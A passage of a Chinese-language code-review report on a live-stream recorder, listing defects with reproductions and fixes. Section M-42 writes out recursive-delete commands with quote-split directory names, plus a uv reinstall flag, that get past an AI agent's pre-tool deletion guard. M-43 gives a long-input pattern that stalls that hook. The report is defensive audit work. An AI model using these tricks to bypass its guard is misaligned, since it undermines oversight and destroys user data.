  | 虎牙小程序 `:1562-1563` | `realLiveStatus="ON"` 但 `baseSteamInfoList=[]` | `{'anchor_name': 'h', 'is_live': True}`（无任何流地址键） | `:1557-1558` 注释刚写避免「is_live=True 且无任何线路」，`:1562` 判空后却原样返回 `is_live: True` |
  | SOOP 公开房 `:3415-3418` | `result=1` 带票据，但 `get_sooplive_cdn_url` 返回无 `view_url`/`view_url=""` | `{'is_live': True, 'm3u8_url': '?aid=AIDKEY', ...}` | 登录态分支 `:3341-3350` 已修 `_view_url` 判空，公开房分支漏改，产出 `'?aid='` 假地址；登录态 `:3418` 还调 `get_url_list` |
  | 网易CC `:3475-3480` | `status=1` 但 `sharefile=""` | `{'is_live': True, 'm3u8_url': '', ...}` | `:3466` 注释称缺失按无源，代码只判 `status==1` 就置 True |
  | Flextv `:3965-3973` | `get_flextv_stream_url` 返回媒体级 `.m3u8`，清单内为相对 `.ts`（`get_play_url_list` 返回 `[]`） | `is_live=True`，返回键仅 `['anchor_name','is_live','new_cookies']`（无 `m3u8_url`） | `m3u8_url` 赋值被绑在 `if play_url_list:` 内，媒体清单解析不出多档就丢唯一主地址 |
  | 淘宝 `:6799-6813` | `ret=["SUCCESS::..."]` 且 `streamStatus=="1"`、`liveUrlList=[]` | `{'is_live': True, 'play_url_list': [], ...}` | 主控用合法 `mtopjsonp1(...)` JSONP 包装桩实测确认，`live_status == "1"` 直接置 True 不查列表非空 |
- **附带核实（不入本族 M 计数）**：虎牙 HLS-only 线路时 `:1585-1589` `record_url` 为 `None`（但 `m3u8_url` 非空，`select_source_url` 可从 m3u8 候选选到，影响有限）；快手旧版 `playUrls` 为 list 的分支 `:1342-1350` `representation` 未补 `or []`（但 `:1342` 注释明确写「上游已不再下发（实测取不到流），代码保留未删」，属遗留低活跃分支，放 L-03 备案）。
- **影响**：这些平台返回「在播标志真但地址缺失/为空」的降级响应时（风控降级、接口字段改名、CDN 子接口失败很常见），`main.py` 在 `select_source_url` 之前先按 `port_info.get("is_live")` 进入在播分支并在开启开播推送时于 `:4177-4181` 发出「直播间状态更新……正在直播中」推送，随后选源发现无地址返回 None 放弃本轮。用户收到假开播提醒却永远录不到，且每轮状态机反复。注：主控核实 `main.py:4073-4076` 的 `record_success(record_host)` 是注释明确说明「解析成功即上报成功样本用于 half-open 闭环」的刻意设计，**不计入**本条影响（纠正子代理把 `record_success` 也列为缺陷的说法）。
- **修复建议**：5 处统一在返回前做「有效流地址收敛」：从 `m3u8_url`/`flv_url`/`record_url`/`play_url_list`（筛非空 str URL）中确认**至少一路非空字符串地址**才置 `is_live=True`，否则按无源处理（`is_live=False` 或保留 anchor_name 告警返回 `is_live=False`）；SOOP 公开房分支复用登录态的 `view_url` 非空判据并用 `urlencode`/正确分隔符拼 `aid`；Flextv 在 m3u8 分支无条件写 `result["m3u8_url"] = play_url`，`play_url_list` 为空时回退 `[play_url]`。
- **修复成本**：中。

#### M-38 `play_url_list` 元素未过滤与 `stream.py` 单条脏数据漏捕 `AttributeError`，致假 URL 或整房在播判离线
- **位置 / 类型**：上游构造 `src/spider.py:4631`（TwitCasting `[url for _, url in sorted_streams]` 未滤值类型）、`:5655-5671`（AcFun `cast(list[dict], _dig_list(...))` 只改类型注解不滤元素）；下游消费 `src/stream.py:1309-1318`（`get_url` 对 `str` 直接当 URL 返回，非 str 非 dict 时 `play_url.get` 抛 AttributeError）、`:594-615`（TikTok `get_video_quality_url` 循环内只 `except (ValueError, TypeError)`）、`:653-663`（`json.loads` 后的 `parsed.get("data")` 未判 dict）、`:820-821,834`（虎牙 `item0.get`、`stream_info_list[0].get` 在过滤前直接取 `[0]`）| 缺陷（类型边界/异常吞噬）/ 中等。
- **主控复核实测**：
  - 对 `stream.get_stream_url({"is_live": True, "anchor_name": "a", "play_url_list": ["not-a-dict"]}, "OD")` 实测返回的 `record_url` 为 **`'not-a-dict'`**（字符串元素被 `get_url` 直接当合法流地址接受）；而 `play_url_list=[None]` 时触发 AttributeError 被装饰器吞成 `is_live=False`（P04 探针结论，主控源码 Read 确认分支）。
  - 调用真实 `stream.get_tiktok_stream_url`（`async def`）传入「1 条有效流 + 1 条 `main` 字段为字符串的坏流」或「`sdk_params` JSON 解析成数组 `"[1,2]"`」：日志打印 `AttributeError: 'str' object has no attribute 'get' in function get_tiktok_stream_url at line: 596`（`:600` / `:663` 同理），最终返回 **`is_live=False`**——尽管同一响应里 `good` 流完全有效！原因是 `:615` 只捕 `(ValueError, TypeError)`，漏了 `AttributeError`，直接违背 `:590-592` 注释「单条脏数据不得穿透整个候选构建……一条坏条目会让装饰器把整个 TikTok 房间吞成未开播」。若 `stream_data` 整体 JSON 是数组（`"[1,2]"`）在 `:663` 同样抛 AttributeError。
  - 调用真实 `stream.get_huya_stream_url`：单条有效虎牙数据返回 `is_live=True`；但第一条 `gameStreamInfoList` 元素为非 dict（如 `"bad-string-entry"`）而后面还有有效线路时，在 `:834` `stream_info_list[0].get("sFlvAntiCode")` 抛 `AttributeError`，整房返回 `is_live=False`（而候选过滤循环到 `:970` 才判 `isinstance(item, dict)`，太晚了）。
- **影响**：上游接口部分字段降级（某档值为 null、某个字典混进字符串或数组）本是常态容错场景，结果单条坏数据把整房其它健康画质候选一起拖垮成「静默离线」（按白名单 5 装饰器吞成 `is_live: False` 无任何告警级归因），在播房间因此不录。
- **修复建议**：① `spider.py:4631` 过滤 `isinstance(v, str) and v`（筛空后无候选则不置 `is_live=True`）；`spider.py:5657` 过滤 `isinstance(it, dict)` 且含非空 str `url`；② `stream.py` `get_video_quality_url` 的 `except` 补 `AttributeError`（或先 `if not isinstance(url_info, dict): continue`、`isinstance(sdk_params, dict)` 判型），`:653-663` `parsed` 判 `isinstance(parsed, dict)` 再取 `data`；虎牙在取 `item0`/`stream_info_list[0]` 前先过滤 `isinstance(x, dict)` 元素列表；③ `get_url` 遇到非 str 且非 dict 元素返回 `""` 而不是 `.get` 崩溃或把任意字符串当 URL（可在非空 str 时加基本 `://` 形态检查或交下游 `_is_recordable_url` 把守）。
- **修复成本**：中。

#### M-39 `get_play_url_list` 对绝对行不做扩展名过滤，媒体播放列表里的 `.ts` 分片被当作清晰度候选返回
- **位置 / 类型**：`src/spider.py:596-607`（`:598-599` `if line.startswith(("https://", "http://")): play_url_list.append(line)` 收所有绝对 URL；只有相对行分支 `:606` 判 `endswith(".m3u8")`；`:605` 注释声称「避免分段清单里的 .ts 行被误当画质」）| 缺陷（m3u8 文本解析逻辑漏洞）/ 中等。
- **主控复核实测**：桩 `async_req` 返回带绝对分片地址的标准媒体清单（`#EXTM3U` + `#EXTINF:4,` + `https://cdn.example.com/seg1.ts` + `seg2.ts`），调用 `spider.get_play_url_list("https://cdn.example.com/live.m3u8")` 实测返回 **`['https://cdn.example.com/seg1.ts', 'https://cdn.example.com/seg2.ts']`**（把 `.ts` 分片当画质列表返回，且非空结果让函数不再触发兜底分支）。
- **影响**：调用方（如 Flextv 等拿到 CDN 直接下发的媒体级清单且分片用绝对 URL 的平台）拿到非空 `play_url_list` 后把它当成「多清晰度画质列表」用于画质下拉与选路，结果所有画质选项都是某个 `.ts` 切片文件 URL——`select_source_url` 选源/探针对非 `.m3u8` 后缀候选走 FLV/启发式分支，选到切片 URL 后直接录制几秒的旧分片或反复录制单个分片而非直播流。注释 `:583` 与 `:605` 均承诺这是「清晰度列表」，实现却混进分片。
- **修复建议**：绝对行分支同样要求 `urllib.parse.urlparse(line).path.lower().endswith(".m3u8")` 才收入（保持与相对行及 `:609-620` 兜底分支一致）；补「绝对 `.ts` 分片清单返回空列表/不污染画质列表」用例。
- **修复成本**：低。

#### M-40 Rust Tars `skip` 未同步本轮负长度修复，注释仍声称「与 Python 原体一致」，加速与纯 Python 回退对畸形帧行为分裂
- **位置 / 类型**：`rust/src/lib.rs:898-932`（`TARS_STRING4` 仍 `self.advance(4 + n)?;` 见 `:903`；`TARS_LIST`/`TARS_MAP` 仍 `0..n.max(0)` 见 `:916,926`，注释 `:901,915` 写「与 Python 原体一致」）对照 `src/platforms/_tars.py:88-115`（Python 已改为 `:94-95` `self._advance(4); self._advance(n)` 负 n 由 `_need` 拒绝、`:106-107,114-115` `n < 0` 直接抛 `ValueError`）；差分基准契约 `src/_dlr_core.pyi:3-4`（「实现语义基准 = 各函数的 Python 原体……不得单边改动」）与 `:39`（「畸形帧统一抛 ValueError」）| 缺陷（Rust 与 Python 回退行为分叉 + 注释失真）/ 中等。
- **主控复核实测**：主控并排 Read 了两侧源码，并用 `git diff faad46f..534c951 -- rust/src/lib.rs` 核实 `skip_inner` 这段自本机 `.pyd` 编译（2026-12-20）以来**未被任何提交修改**，因此 `.pyd` 探针对应的就是当前 `lib.rs` 源码逻辑：Python 侧对 STRING4 长度 `-1` 实测抛 `ValueError: bad tars length`；Rust 侧 `advance(4 + (-1))` 只推进 **3** 字节且不报错（游标错位），`n <= -4` 时 `4+n <= 0` 还可能零推进/负推进绕过预期；LIST/MAP `n = -1` 时 `0..n.max(0)` 空循环返回成功（产出 `('online', ...)` 等事件）而 Python 抛 `ValueError`。P12 用 `.pyd` `decode_hy_push` 与 Python 原体做 50,000 组随机字节帧对拍实测出现 **27 例一边报错一边正常产出**的分歧。
- **影响**：虎牙弹幕解码优先走 Rust 扩展（本机已装），关闭/缺失扩展或 CI `rust-ext` 差分测试走纯 Python 回退：同一畸形帧在两条路径上一侧被判安全 `ValueError` 丢弃、另一侧游标错位后继续解析后续字段产出伪造弹幕或在线状态事件（或相反漏解析），违反仓内「差分语义唯一基准 = Python」铁律；源码注释继续写「与 Python 原体一致」误导后来者以为两侧已对齐。
- **修复建议**：把 `lib.rs` `skip_inner` 的 `TARS_STRING4` 改为与 Python 相同的 `self.advance(4)?; self.advance(n)?;`（依赖 `advance`/`need` 对负步长拒绝——先核对 Rust `advance` 对负 `i64` 的处理再改，必要时显式 `if n < 0 { return Err(...) }`），`LIST`/`MAP` 的 `n < 0` 改为返回 `Err(...)` 而非 `n.max(0)`，修正 `:901,915` 过期注释并在 Rust 单测和 `tests/test_tars_frames.py`/`tests/test_differential_rust_core.py` 补负长度与随机畸形差分用例；改后由用户执行 `maturin develop --release` 重编本地 `.pyd`。
- **修复成本**：中。

#### M-41 Rust `is_valid_ipv6` 过滤空组误判非法 IPv6，`is_same_probe_scope` 违背 `ValueError` 契约并走保留 Cookie 分支
- **位置 / 类型**：`rust/src/lib.rs:178-179`（`left.split(':').filter(|g| !g.is_empty())` / `right.split(':')` 把空段全滤掉）、`:211-216`（非压缩形态只数非空组数）；契约注释 `lib.rs:739-743`（「urlsplit 对非法括号主机名抛 ValueError……`Err(msg)` 必须原样转成 Python ValueError」）、`src/_dlr_core.pyi:26,33-35`；消费侧 `src/stream_select.py:630-656`（`_is_same_probe_scope` 直接返回 `_dlr_core_mod.is_same_probe_scope` 结果，`ValueError` 不在此处捕获；`_headers_for_derived_hop` 判 True 即 `return dict(headers)` 保留全部头）| 缺陷/安全（Rust 差分契约违背影响凭据头判断）/ 中等。
- **主控复核实测**：用 ASCII 输入 `"http://[:1:2:3:4:5:6:7:8]/live.m3u8"`（以单个 `:` 开头但只有一个而非 `::` 双冒号压缩符，是非法 IPv6）：
  - Python `urllib.parse.urlsplit(...)` 实测抛 **`ValueError`**（`is_recordable_url` 在 Python 纯实现中因此为 False）；
  - `_dlr_core.is_recordable_url("http://[:1:2:3:4:5:6:7:8]/live.m3u8")` 实测返回 **`True`**（因为 `:1:...` 被 `split(':')` 滤掉空串后变成恰好 8 个合法 hex 组）；
  - `_dlr_core.is_same_probe_scope("http://[:1:2:3:4:5:6:7:8]/a.m3u8", "http://[:1:2:3:4:5:6:7:8]/seg.ts")` 实测返回 **`True`**，而不是契约要求的 `ValueError`（同样已用 git diff 核实这段代码自 `.pyd` 编译后未变，与 `lib.rs` 源码一致）。
- **影响**：在启用 Rust 扩展且输入为 ASCII 的默认路径下（`stream_select.py:634`），非法括号 IPv6 URL ① 通过了本应拦截异常形态的 `_is_recordable_url`（PyO3 注释 `:26` 明确称该函数是「防 ffmpeg 选项注入的安全防线」）；② `_is_same_probe_scope` 不抛契约 `ValueError` 而返回 True，使 `_headers_for_derived_hop` 进入同域分支**保留原请求头（含 Cookie）**并继续向该畸形派生地址发起探针——而纯 Python 路径本应抛 `ValueError` 走保守异常出口。虽此类畸形 host 在 httpx 建连解析时多半还会报错，但「契约 ValueError 被静默变成 True 且保留凭据头」正是代码注释反复警告的高危漂移形态。
- **修复建议**：`is_valid_ipv6` 不能无条件 `.filter(|g| !g.is_empty())`：把 `::` 压缩段与普通段分开处理，非压缩部分出现空组（如开头单 `:` 或结尾单 `:` 或中间空组）立即 `return false`（与 CPython `ipaddress`/`urlsplit` 规则逐条对齐）；补 Rust vs Python 在畸形方括号 host 上的对拍用例（覆盖 `[:...]`、双冒号边界、`[1:2:...:9]` 多组等），确保 `is_recordable_url` 与 `is_same_probe_scope` 在 Python 抛 `ValueError` 时扩展也严格抛 `ValueError`。修复后重编 `.pyd`。
- **修复成本**：中。

---

### 4.6 删除守卫、停录 VBS、仓库跟踪与测试回归锁（M-42～M-46）

#### M-42 删除守卫可被 shell 引号拼接绕过受保护目录检查，`uv pip install --reinstall` 绕过批量重装守卫
- **位置 / 类型**：`scripts/agent_hook_guard.py:365-379`（`_protected_hit` 直接在**未做 shell 去引号拼接归一化**的原始字符串上跑 `rf"(?<![\w.\-]){re.escape(name)}(?![\w.\-])"`）、`:382-387`（`check_bash_command` 按 `_statements` 切分后调 `_protected_hit`）、`:122-126`（`_PIP_FORCE_REINSTALL_RE` 只认 `--force-reinstall`，无 uv `--reinstall`）| 安全（前置防线绕过）/ 中等。
- **主控复核实测**（纯函数调用 `g.check_bash_command`，绝不执行真实删除/安装）：
  ```
  guard('rm -rf logs*')                                -> 'R-CLEAN-SCOPE'（上轮 S-03 已修好）
  guard('rm -rf lo"gs')                                -> None（放行！）
  guard("rm -rf lo'gs")                                -> None（放行！）
  guard('rm -rf sc"ripts"')                            -> None（放行 scripts/！）
  guard('rm -rf LOGS') / guard('rm -rf logs/*')         -> 'R-CLEAN-SCOPE'（这两类已正确拦截）
  guard('uv pip install --reinstall -r requirements.txt')        -> None（放行！）
  guard('uv pip install --force-reinstall -r requirements.txt')  -> 'R-PIP-BULK'（对照组拦截正常）
  ```
  主控另用完全无害的 `bash -c 'printf "%s|%s\n" lo"gs" sc\'ript\'s'` 实证 bash 的引号移除语义：shell 实际把 `lo"gs` 与 `sc'ript's` 解析成字符串 **`logs|scripts`**——也就是说上述命令在真实 Bash 里执行的正是 `rm -rf logs` 和删除维护目录 `scripts`。
  - 守卫文件头 `:14-16` 声明「目录名集合、命令形态逐字取自 AGENTS.md……真正的『拦』只在这一站（PreToolUse exit 2）」，并未把「单引号内嵌词中间」排除在声明边界之外。
- **影响**：AI Agent 生成的清理命令只要路径段里混有引号边界（例如字符串拼接脚本 `"lo" "gs"`、`lo'gs'`、路径含引号包一半等生成形态）就能让 PreToolUse 删除面守卫完全失明并放行对 `logs/`、`downloads/`、`recordings/`、`backup_config/` 甚至 `scripts/` 正式维护脚本的递归强制删除；`uv`（仓内有 `uv.lock`、团队明确使用 uv）的 `--reinstall` 等价 pip `--force-reinstall` 触发整批卸载重装，绕过防沙箱清空包目录的 R-PIP-BULK 红线。
- **修复建议**：① 在 `_statements` 切分后，对每条删除语句先做 shell 引号归一化生成一份「去引号拼接投影文本」（剔除成对 `'`/`"` 并把被引号分隔的相邻路径字符连成连续 token，同时保留空白/操作符边界），在该投影上跑 `_protected_hit` 与裸通配判断；② R-PIP-BULK 在 uv pip install 语境补 `--reinstall`（如正则 `\b(?:uv\s+)?pip[0-9.]*\s+install\b[^|;&\n]*(?:--force-reinstall|--reinstall)` 配合 `-r`/`requirements.txt` 上下文避免误伤单包普通重装，按守卫既有粒度取舍）；③ 把 `lo"gs`、`lo'gs`、`sc"ripts"`、`uv pip install --reinstall -r requirements.txt` 加进 `tests/test_agent_hook_guard.py` 反向锁。
- **修复成本**：低。

#### M-43 `agent_hook_guard` 的 `_RECURSIVE_FORCE_RE` 多分支相邻 `[^\n]*` 呈 O(n²) 回溯，长命令同步阻塞 PreToolUse
- **位置 / 类型**：`scripts/agent_hook_guard.py:141-148`（`_RECURSIVE_FORCE_RE` 含 `(?:[rR]|recursive)(?=\s|$)[^\n]*...` 等分支）及 `:435`（每个删除语句调 `_RECURSIVE_FORCE_RE.search(statement)`）| 性能缺陷（正则二次回溯 ReDoS 阻塞钩子）/ 中等。
- **主控复核实测**：构造不含任何真实路径/破坏动作开关组合的纯字符串 `"rm " + " ".join(["-r"]*n) + " /tmp/nonexistent_mc_bench"`（每个 `-r` 后跟空格所以第 4 分支 `[^\n]*` 反复从头扫描行尾都找不到 `-f`），调用 `g.check_bash_command` 计时实测：
  ```
  n = 1000 -> 0.069 s
  n = 2000 -> 0.220 s
  n = 4000 -> 0.880 s   （严格约 4 倍递增，典型 O(n²) 曲线；外推 16000 个 token 约 14 秒）
  ```
- **影响**：PreToolUse 钩子是**同步阻塞**在每次工具调用前的（`.qoder/settings.json` 未给该 hook 配超时），一条几千 token 的单行 Bash 命令（压缩 JS/Python 代码、密集短参数构建脚本、日志单行粘贴）只要含多个 `-r` 且无配对 `-f` 就能卡住钩子数秒到数十秒，拖慢或触发宿主工具调用超时。
- **修复建议**：去掉跨子句 `[^\n]*` 回溯：先用 `tokens = re.findall(r"(?<!\S)-{1,2}[A-Za-z]+(?=\s|$)|(?<!\S)/[sqSQ](?=\s|$)", statement)` 提取独立开关 token 集合，再在 token 集合上判（`{'-r','-R','--recursive'}` 与 `{'-f','-F','--force'}` 是否存在，或连写短簇 `-rf`）——把正则匹配复杂度降为 O(n) 线性扫描。补长输入耗时上限测试（如 8000 个 token 在 0.2s 内返回）。
- **修复成本**：低。

#### M-44 `StopRecording.vbs` 的 `ContainsAtWordBoundary` 与 `IsRecorderPython` 只验左边界不验右边界，可误杀相似目录下的无关进程
- **位置 / 类型**：`StopRecording.vbs`（UTF-16LE 编码，行号为 Python `read_bytes().decode("utf-16").splitlines()` 的 1-based 行号）：`:53`（`Const APP_DIR_KEY = "douyinliverecorder"`）、`:49`（`ENTRY_SCRIPTS = "main.py|gui.py|web.py"`）、`:301-325`（`IsRecorderPython` 查 `names(i)` 用 `InStr` 循环）、`:348-369`（`IsPathAnchored`：`:358` 注释写「命中处**前后**都须是分隔符/引号/空格或串尾」、`:366-367` 注释写「裸子串会让 `douyinliverecorder-archive` 这类无关路径一并命中……」并声称已用 `ContainsAtWordBoundary`）、`:376-392`（`ContainsAtWordBoundary` 函数体只有 `prev` 左字符检查，**完全没有读取或判断 `next` 右字符**）| 逻辑（词边界函数半边实现导致误杀）/ 中等。
- **主控复核实测**：逐行读取 UTF-16 解码的 VBS 源码确认 `ContainsAtWordBoundary`（`VBS:376-392`）逻辑为：`InStr` 找到 `key` → 若 `pos=1` 或 `Mid(s, pos-1, 1)` 属于 `\ / 空格 "` 就立即 `True : Exit Function`，从未读取命中词之后的字符。因此：
  - 对路径 `D:\tools\douyinliverecorder-backup\bin\ffmpeg.exe`：查找 `APP_DIR_KEY`（`douyinliverecorder`）时左字符 `prev` 是 `\` 即返回 True，`douyinliverecorder` 后面紧跟的 `-backup` 完全被忽略 → `IsPathAnchored`（`VBS:368`）判 True → 其它工具目录里的 `ffmpeg.exe` 进入 `ffmpegList` 被 WMI/taskkill 强杀（尽管 `:358` 注释刚刚声称「D:\dlr-backup 不会命中」，`appDir` 分支用了正确的 `ContainsAtDirBoundary`，但关键字兜底分支 `:368` 用的 `ContainsAtWordBoundary` 并不具备承诺的双侧边界）。
  - `IsRecorderPython`（`VBS:321` 起）对 `main.py`/`gui.py`/`web.py` 同样若只查 `prev` 则 `...\main.py.bak` 这类脚本也会命中。
- **影响**：用户机器上其它相关项目/旧版本备份目录（名字以 `douyinliverecorder` 开头加 `-backup`、`-old`、`2` 等后缀，非常常见）里的 `ffmpeg.exe` 会在用户只想停本程序录制时被无差别强杀（本程序文件头明确要求「宁可漏杀，不可误杀」）；`main.py.bak` 等备份脚本进程也可能被误判。
- **修复建议**：在 `ContainsAtWordBoundary` 中计算命中词末尾位置 `afterPos = pos + Len(key)`，读取 `nextCh = IIf(afterPos > Len(s), "", Mid(s, afterPos, 1))`，要求 `nextCh = ""` 或属于明确分隔符集合（`\`、`/`、空格、`Chr(34)`，对 `APP_DIR_KEY` 若允许目录名紧跟路径分隔符自然满足，注意不要把字母数字、`-`、`_` 放行——若希望 `douyinliverecorder-backup` 也不命中就不把 `-` 列为右边界）；`IsRecorderPython` 同样检查 `names(i)` 命中后的下一字符非字母数字/`.`。修改后保持 UTF-16LE BOM + CRLF 编码（项目记忆/锁要求），并补纯文本比对回归用例（`douyinliverecorder-archive` 返回 False）。同时关注 `VBS:103` 失败仍 `Quit(0)`（见 L-11）。
- **修复成本**：低。

#### M-45 上轮整改新增回归锁 `test_review_20261226_regressions.py` 有 4 处断言过弱/可假绿
- **位置 / 类型**：`tests/test_review_20261226_regressions.py:74-79`、`:110-113`、`:198-204`、`:207-211` | 测试（回归锁假绿/断言强度不足）/ 中等。
- **主控逐项复核实测**（主控已实跑该文件确认当前全绿，进而做「缺陷注入」反向验证）：
  1. **S-01 内网入口拒绝锁（`:74-79`）被生产 `except Exception` 吞成恒绿**：测试的 `fail_acquire` 桩抛 `AssertionError`，断言 `await async_http.async_req("http://127.0.0.1:6379/") == ""`；而 `src/async_http.py` 外层 `except Exception`（`:478` 一带，P15 已实读）捕获 `AssertionError` 并返回失败默认值 `""`。主控在内存中把入口判据 `async_http._redirect_hop_rejection_reason` 替换成 `lambda *a, **k: None`（**彻底拆除 S-01 入口防线**）后跑原测试逻辑：`async_req` 返回 `''`，断言 **`== ""` 依然通过（True）**！这把 S-01 最核心的内网入口锁变成了「只要异常被吞返回空串就绿」的摆设。
  2. **L-06 pre-commit 排除锁（`:207-211`）把注释算进计数**：断言 `pre.count("src/javascript/") >= 2`。主控 Grep 实查 `.pre-commit-config.yaml` 中该串共 3 处：1 行是**注释**（`:22`），2 行才是两个 hook 的 `exclude`（`:24,26`）。主控在内存中删掉其中一个 hook `exclude` 里的 `src/javascript/` 后，`count` 仍为 **2**，断言 `>= 2` **依然为 True**（该 hook 随后就会改写 `-text` 钉定 JS 破坏字节哈希）。同段 retry 锁只断言 `'if [ "$attempt" -lt "$RETRY_ATTEMPTS" ]' in action` 孤立子串存在——把 `sleep "$wait_seconds"` 移出该 `if` 块仍满足子串包含。
  3. **M-16 ICO 负载锁（`:110-113`）只覆盖三个判据子句之一**：`src/ui_icons.py:134` 防线为 `bytes_in_res == 0 or image_offset < dir_end or image_offset + bytes_in_res > len(data)` 三子句；测试构造的两帧 `bytes_in_res` 和 `image_offset` **全为 0**，只打中第一子句。删掉后两子句（偏移重叠目录头/越界）全仓 ICO 测试照样绿（`test_ui_icons.py` 辅助构造函数只造合法偏移）。
  4. **L-05 VBS `taskkill` rc 锁（`:198-204`）只做 `"failedCount" in text` 子串包含**：主控从 VBS 解码文本中删除真正的失败累加行（`If rc <> 0 And rc <> 128 Then failedCount = failedCount + 1`）与 `If failedCount > 0` 告警分支后，测试里 5 条 `... in text` 断言**全部仍为 True**。
- **影响**：上轮报告之所以敢宣布「S-01、M-16、L-05、L-06 已修」很大程度上依赖这份新回归锁，但这 4 条锁无法证明对应防线存在：未来重构或误改撤掉防线时 CI 不会变红，形成「安全修复已有锁保护」的虚假安全感（其中 S-01 锁失效直接影响最高等级安全防线）。
- **修复建议**：
  - S-01 锁：`fail_acquire` 改为向外部列表 `acquired.append(...)` 后返回受控响应（不依赖抛 `AssertionError` 逃逸），断言 `acquired == []`（根本没发起 client 获取）；或抛 `BaseException` 派生自定义哨兵异常（不被 `except Exception` 吞）并用 `pytest.raises` 断言它抛出。
  - pre-commit 锁：用 `yaml.safe_load` 按 hook `id` 精确取出 `trailing-whitespace` 与 `end-of-file-fixer` 两个 hook 各自的 `exclude` 字符串，分别断言 `"src/javascript/" in hook["exclude"]`；retry 锁用 YAML 取 `run` 脚本块（或 bash 实跑计数）验证 `sleep` 只在非末次分支内执行。
  - ICO 锁：补 `bytesinres=32, imageoffset=0`（重叠目录头）与 `bytesinres=32, imageoffset=10000`（越出文件尾）两组独立断言。
  - VBS 锁：改为断言完整可执行语句子串（如 `"If rc <> 0 And rc <> 128 Then failedCount = failedCount + 1"` 与 `"If failedCount > 0 Then"`），而非变量名存在。
- **修复成本**：低。

#### M-46 运行时房间配置文件 `config/URL_config.ini` 仍被 git 跟踪，与 AGENTS「须保持忽略」红线及 `.gitignore` 规则冲突
- **位置 / 类型**：`config/URL_config.ini:1-15`（被 git 跟踪）、`.gitignore:219`（本轮已改为 `config/*.ini` 通配，但 git 对已跟踪文件不生效）、`AGENTS.md:22`（明确写「`config/URL_config.ini` 及新增同类运行时文件须保持忽略」）| 安全/流程（运行时配置误入库与误提交）/ 中等。
- **主控复核实测**：
  - `git ls-files config/URL_config.ini` 输出 `config/URL_config.ini`（确实被跟踪）；`git log -1 --format='%h %s' -- config/URL_config.ini` 为 `870dee4 更新4.3`（2026-09-26 遗留的历史跟踪状态，本轮 `534c951` 改了 `.gitignore` 但没有 `git rm --cached` 取消跟踪）。
  - 实读文件全部 15 行：当前全部是 `#` 注释掉的示例直播间链接（但带有真实平台主播昵称文本），无 Cookie 凭据（因此不报凭据泄露）。与刻意入库的 `config.ini`（注释明确声明为脱敏基线模板）不同，`URL_config.ini` 是运行时持续被引擎读写（写主播名、规范化 URL、注释失效行）的活动文件，AGENTS 也明确把它定义为「不跟踪的运行时文件」。
- **影响**：开发者在本地使用这份被跟踪的 `config/URL_config.ini` 录入自己常看的房间链接（其中不乏带个人分享 token 或隐私偏好的直播间地址）后执行 `git commit -a` / `git add -A`，git 会照常把这些改动暂存并提交——`.gitignore` 里的 `config/*.ini` 对它完全无效，容易把私人房间配置、带 token 的链接 diff 或本地环境痕迹一并推送公开仓库。
- **修复建议**：执行 `git rm --cached config/URL_config.ini` 把它移出索引、保留本地文件由 `.gitignore` 正常忽略（如希望仓库提供新人示例，另存为不被运行时写入的 `config/URL_config.example.ini` 示例名，并把 CI/启动逻辑对不存在时的自建行为确认一遍）；在文档或 README 同步说明首次使用复制示例即可（按 AGENTS README 改动纪律跑 `sync_metadata.py`）。
- **修复成本**：极低（注意这会改变 git 索引状态，需在用户确认整改时执行，本轮只读不动）。

---

### 4.7 桌面 GUI 与主题/配置健壮性（M-47～M-51，处置状态同前：未修）

#### M-47 GUI 高级设置弹窗保存漏判 `"reload"` 裁决，把外部刚写入的新凭据覆盖回旧文本
- **位置 / 类型**：`src/gui_qt/settings_dialog.py:159-179`（`save_config` 只在 `:162` 判 `config_change_verdict(...) == "conflict"`，随后直接 `save_text_to_file(editor_text, ...)`）；对照已修复的主窗口 `src/gui_qt/main_window.py`（P11 实读确认其 `"reload"` 分支改为重新 `load_url_config()` 后 return）| 缺陷（外部配置/凭据被覆盖）/ 中等。
- **主控复核实测**：`QT_QPA_PLATFORM=offscreen` 下创建真实 `AdvancedSettingsDialog(None, cfg_file, log_cb)`（构造签名 `(parent, config_file, log)`，实参已在临时文件验证）：外部改写临时 `config.ini` 写入新 Cookie `NEW_REFRESHED_COOKIE` 与新键而编辑器内容未动时，先调真实 `config_change_verdict` 得裁决结果为 **`"reload"`**；随后调用 `dlg.save_config()`，实测磁盘里的 `NEW_REFRESHED_COOKIE` **消失**（被旧 `editor_text` 覆盖回旧值），且全程无冲突提示弹窗。`src/gui_qt/shared.py` 的 `config_change_verdict` 在「磁盘已变、编辑器未改」时明确返回 `"reload"` 意为静默跟随磁盘，但此方法只拦了 `"conflict"`。
- **影响**：录制子进程在后台运行刷新 Cookie/token 或补写配置后，若用户在 5s 轮询重载（`settings_dialog.py:146-154` 的定时刷新）触发前打开/聚焦高级设置并点「保存配置」，就会用打开窗口时的旧快照无声覆盖刚刷新的登录凭据（导致下次平台请求立刻失效掉线），属于上轮 M-16 修复未同步到弹窗孪生路径的残留。
- **修复建议**：在 `settings_dialog.py` 的 `save_config` 开头对 `config_change_verdict` 判 `== "reload"` 的分支调用 `self._load_config()`、提示已同步外部改动后 `return`（与 `main_window.py` 修法逐字同口径），并补「外部改凭据 + 编辑器未动时点保存不覆盖」的 offscreen Qt 回归用例。
- **修复成本**：低。

#### M-48 GUI 主题/缩放偏好读取漏捕 `UnicodeDecodeError`，GBK 保存过 `config.ini` 后启动 GUI 即抛错崩溃
- **位置 / 类型**：`src/ui_theme.py:68-72`（`except OSError, configparser.Error:`）、`src/ui_scale.py:79-82`（同款 except）；无保护调用入口 `src/gui_qt/main_window.py:457`（`saved_theme = load_theme_preference(self.main_config_file)`）、`:461`（`saved_scale = load_scale_preference(...)`，位于 `MainWindow.__init__` 初始化链内）| 缺陷（启动崩溃）/ 中等。
- **主控复核实测**：向 `%TEMP%` 写入按 GBK 编码的 `config.ini`（含中文注释行，中文 Windows 记事本默认 ANSI/GBK 保存即得此文件），分别调用 `load_theme_preference` 与 `load_scale_preference`：两者均**抛出 `UnicodeDecodeError`**（因为 `UnicodeDecodeError` 是 `ValueError` 子类，不属于 `OSError` 或 `configparser.Error`），没有被 except 捕获返回空串。直接违背 `ui_theme.py:71` 注释「损坏/不可读的配置按『未设置』处理：主题选择永远不能阻断 GUI 启动」。
- **影响**：中文 Windows 用户用记事本打开 `config.ini` 修改配置并直接「保存」（记事本默认 ANSI 即 GBK，一旦文件含中文注释就带非 UTF-8 字节），随后启动 GUI 在 `MainWindow` 构造阶段直接异常退出，面板完全打不开；CLI 因用 `errors="ignore"` 或自身读取逻辑表现不同，表现为「CLI 能跑、GUI 起不来」。
